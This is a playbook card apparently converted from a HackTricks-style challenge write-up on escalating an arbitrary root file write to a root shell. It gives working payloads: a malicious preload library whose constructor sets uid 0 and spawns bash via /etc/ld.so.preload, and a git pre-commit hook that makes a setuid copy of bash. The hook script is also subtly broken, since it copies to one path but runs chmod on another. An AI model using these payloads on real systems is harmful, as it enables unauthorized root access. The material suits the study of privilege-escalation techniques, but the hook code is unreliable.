---
id: challenge-arbitrary-file-write-to-root-fb62ae
name: Arbitrary File Write to Root
description: This file behaves like LD_PRELOAD env variable but it also works in SUID binaries.\ If you can create it or modify it, you can just add a path to a library that will be loaded with each executed binary. For example: echo "/tmp/pe.so" > /etc/ld.so.preload
category: misc
triggers: [arbitrary file write to root, general, unknown, arbitrary, file, write, root]
tools: [file, git]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-053a5e5d97d9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Arbitrary File Write to Root

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-053a5e5d97d9.json` (`TECH-A096E52FAA3186A0`)
**Source validation:** `imported`

## When to use

- Arbitrary File Write to Root
- general
- Unknown

## Steps

### 1. /etc/ld.so.preload

This file behaves like LD_PRELOAD env variable but it also works in SUID binaries.\ If you can create it or modify it, you can just add a path to a library that will be loaded with each executed binary. For example: echo "/tmp/pe.so" > /etc/ld.so.preload

```bash
#include 
#include 
#include 

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### 2. Git hooks

Git hooks are scripts that are run on various events in a git repository like when a commit is created, a merge... So if a privileged script or user is performing this actions frequently and it's possible to write in the .git folder, this can be used to privesc. For example, It's possible to generate a script in a git repo in .git/hooks so it's always executed when a new commit is created: {% code overflow="wrap" %}

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/b' > pre-commit
chmod +x pre-commit
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
